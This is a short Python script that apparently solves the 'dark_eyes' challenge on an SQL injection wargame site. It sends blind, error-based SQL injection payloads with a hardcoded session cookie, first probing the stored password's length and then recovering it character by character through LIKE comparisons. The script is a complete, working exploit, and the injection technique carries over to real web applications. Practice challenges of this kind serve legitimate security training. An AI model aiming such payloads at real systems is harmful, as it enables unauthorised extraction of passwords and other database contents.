import requests
import string

url = "https://los.rubiya.kr/chall/dark_eyes_4e0c557b6751028de2e64d4d0020e02c.php"

def req(pw):
    res = requests.get(url, params={ 'pw': pw }, cookies={'PHPSESSID': '6tpqi89iuquoqb8ec50292dv69'})

    return res.text

def leak(payload):
    resp  = req(f"' or (select @a:=pw) union select {payload} or exp(~'a') #")
    return len(resp.strip()) != 0

length = 0

while True:
    print("Trying:", length)
    if leak(f"length(@a)={length}"):
        print("Length:", length)
        break
        
    length += 1

password = ''
charset = string.digits + string.ascii_lowercase

while len(password) < length:
    for char in charset:
        print("Trying:", char, '|', password)
        if leak(f"@a like '{password}{char}%'"):
            password += char
            break

print("Password:", password)

if "clear" in req(password).lower():
    print("> Success")